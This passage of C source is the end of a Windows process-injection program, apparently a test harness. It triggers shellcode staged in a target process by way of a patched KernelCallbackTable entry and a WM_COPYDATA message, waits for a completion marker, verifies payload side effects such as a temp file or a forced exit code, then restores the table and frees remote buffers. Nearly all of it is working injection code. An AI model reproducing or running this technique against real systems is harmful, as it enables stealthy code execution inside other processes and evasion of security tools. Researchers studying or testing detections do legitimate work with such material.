    /* 6. Trigger via WM_COPYDATA on the target's UI thread. */
    {
        static const WCHAR trigger_msg[] = L"procinj13-kct";
        COPYDATASTRUCT cds;
        cds.dwData = 0x4B435431UL; /* "1TCK" */
        cds.cbData = (DWORD)(sizeof(trigger_msg));
        cds.lpData = (PVOID)trigger_msg;

        SetLastError(0);
        send_ret = SendMessageTimeoutW(hwnd, WM_COPYDATA, (WPARAM)hwnd,
                                       (LPARAM)&cds,
                                       SMTO_ABORTIFHUNG | SMTO_BLOCK,
                                       timeout_ms, &send_result);
        if (send_ret == 0) {
            fprintf(stderr, "[-] SendMessageTimeoutW(WM_COPYDATA) failed/timed out "
                            "(error %lu)\n", GetLastError());
            if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
                process_exited = TRUE;
            }
            /* Do not bail yet: the callback may still have executed. */
        } else {
            printf("[+] SendMessageTimeoutW(WM_COPYDATA): returned result=0x%llx\n",
                   (unsigned long long)send_result);
        }
    }

    /* 7. Wait for the wrapper stub completion marker or target exit. */
    start_ms = GetTickCount();
    for (;;) {
        if (!read_remote(h_proc, data_addr + STATE_OFFSET, &state, sizeof(state))) {
            if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
                process_exited = TRUE;
                GetExitCodeProcess(h_proc, &process_code);
            }
            break;
        }
        if (state == STATE_DONE) {
            break;
        }
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            process_exited = TRUE;
            GetExitCodeProcess(h_proc, &process_code);
            break;
        }
        elapsed_ms = GetTickCount() - start_ms;
        if (elapsed_ms >= timeout_ms) {
            break;
        }
        Sleep(POLL_MS);
    }

    if (state == STATE_DONE) {
        elapsed_ms = GetTickCount() - start_ms;
        printf("[+] payload completion marker observed (state=DONE) after %lu ms\n",
               (unsigned long)elapsed_ms);
    } else if (process_exited) {
        printf("[+] target process exited during callback dispatch, exit code=%lu\n",
               (unsigned long)process_code);
    } else {
        fprintf(stderr, "[-] payload trigger timed out after %lu ms (state=%lu)\n",
                (unsigned long)timeout_ms, (unsigned long)state);
        if (state == STATE_RUNNING) {
            leave_remote = TRUE;
            fprintf(stderr, "[-] payload still running; leaving staged buffers at "
                            "code=0x%llx data=0x%llx\n",
                    (unsigned long long)code_addr, (unsigned long long)data_addr);
        }
    }

    /* 8. Restore the original KernelCallbackTable entry as soon as possible. */
    if (patched && !process_exited) {
        if (!patch_callback_entry(h_proc, entry_addr, orig_callback, NULL)) {
            fprintf(stderr, "[-] failed to restore KernelCallbackTable[%lu]; "
                            "leaving staged buffers allocated\n", callback_index);
            leave_remote = TRUE;
            goto verify;
        }
        patched = FALSE;
        printf("[+] restored KernelCallbackTable[%lu] = 0x%llx\n",
               callback_index, (unsigned long long)orig_callback);
        Sleep(SETTLE_MS);
    }

verify:
    /* 9. Verify embedded payload side effects. */
    if (result_check && strcmp(result_check, "create_temp_file") == 0) {
        WCHAR temp_dir[MAX_PATH + 1];
        WCHAR path[MAX_PATH + 64];
        DWORD n;
        if (state != STATE_DONE || process_exited) {
            fprintf(stderr, "[-] create_temp_file payload did not complete cleanly "
                            "(state=%lu, exited=%d)\n",
                    (unsigned long)state, process_exited);
            goto cleanup;
        }
        n = GetTempPathW(MAX_PATH, temp_dir);
        if (n == 0 || n >= MAX_PATH) {
            fprintf(stderr, "[-] GetTempPathW failed; cannot verify create_temp_file\n");
            goto cleanup;
        }
        swprintf(path, sizeof(path) / sizeof(path[0]),
                 L"%ls%lu.txt", temp_dir, (unsigned long)target_pid);
        if (GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
            wprintf(L"[+] verified temp file created: %ls\n", path);
        } else {
            fprintf(stderr, "[-] expected temp file not found for pid %lu\n",
                    (unsigned long)target_pid);
            goto cleanup;
        }
    } else if (result_check && strcmp(result_check, "exit_error") == 0) {
        if (!process_exited) {
            if (WaitForSingleObject(h_proc, timeout_ms) == WAIT_OBJECT_0) {
                process_exited = TRUE;
                GetExitCodeProcess(h_proc, &process_code);
            }
        }
        if (!process_exited || process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %s%lu\n",
                    process_exited ? "" : "still running (",
                    (unsigned long)process_code);
            if (!process_exited) {
                fprintf(stderr, ")\n");
            }
            goto cleanup;
        }
        printf("[+] verified target terminated by shellcode with exit code 42\n");
    } else if (result_check && strcmp(result_check, "print_message") == 0) {
        if (state != STATE_DONE || process_exited) {
            fprintf(stderr, "[-] print_message payload did not complete cleanly "
                            "(state=%lu, exited=%d)\n",
                    (unsigned long)state, process_exited);
            goto cleanup;
        }
        printf("[+] print_message payload completed (state=DONE)\n");
    } else if (state != STATE_DONE && !process_exited) {
        fprintf(stderr, "[-] payload execution marker not observed\n");
        goto cleanup;
    }

    if (patched && !process_exited) {
        /* Verification failed before restoration? Deferred above. */
        goto cleanup;
    }

    /* 10. Wait for target stability and restore/free remote allocations. */
    if (!process_exited) {
        if (WaitForSingleObject(h_proc, 100) == WAIT_OBJECT_0) {
            process_exited = TRUE;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited, exit code=%lu\n",
                   (unsigned long)process_code);
        } else {
            printf("[+] target process still running and stable\n");
        }
    }

    rc = 0;

cleanup:
    /* Always try to restore the table entry on failure paths after patching. */
    if (patched && h_proc && !process_exited) {
        if (patch_callback_entry(h_proc, entry_addr, orig_callback, NULL)) {
            patched = FALSE;
            printf("[+] restored KernelCallbackTable[%lu] = 0x%llx during cleanup\n",
                   callback_index, (unsigned long long)orig_callback);
        } else {
            fprintf(stderr, "[-] cleanup could not restore KernelCallbackTable[%lu]\n",
                    callback_index);
            leave_remote = TRUE;
        }
    }

    if (h_proc && !process_exited && !leave_remote) {
        if (remote_code) {
            VirtualFreeEx(h_proc, remote_code, 0, MEM_RELEASE);
        }
        if (remote_data) {
            VirtualFreeEx(h_proc, remote_data, 0, MEM_RELEASE);
        }
    }
    if (h_proc) CloseHandle(h_proc);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned && pi.hThread) {
        CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (sc_owned) {
        free((void *)sc);
    }

    return rc;
}
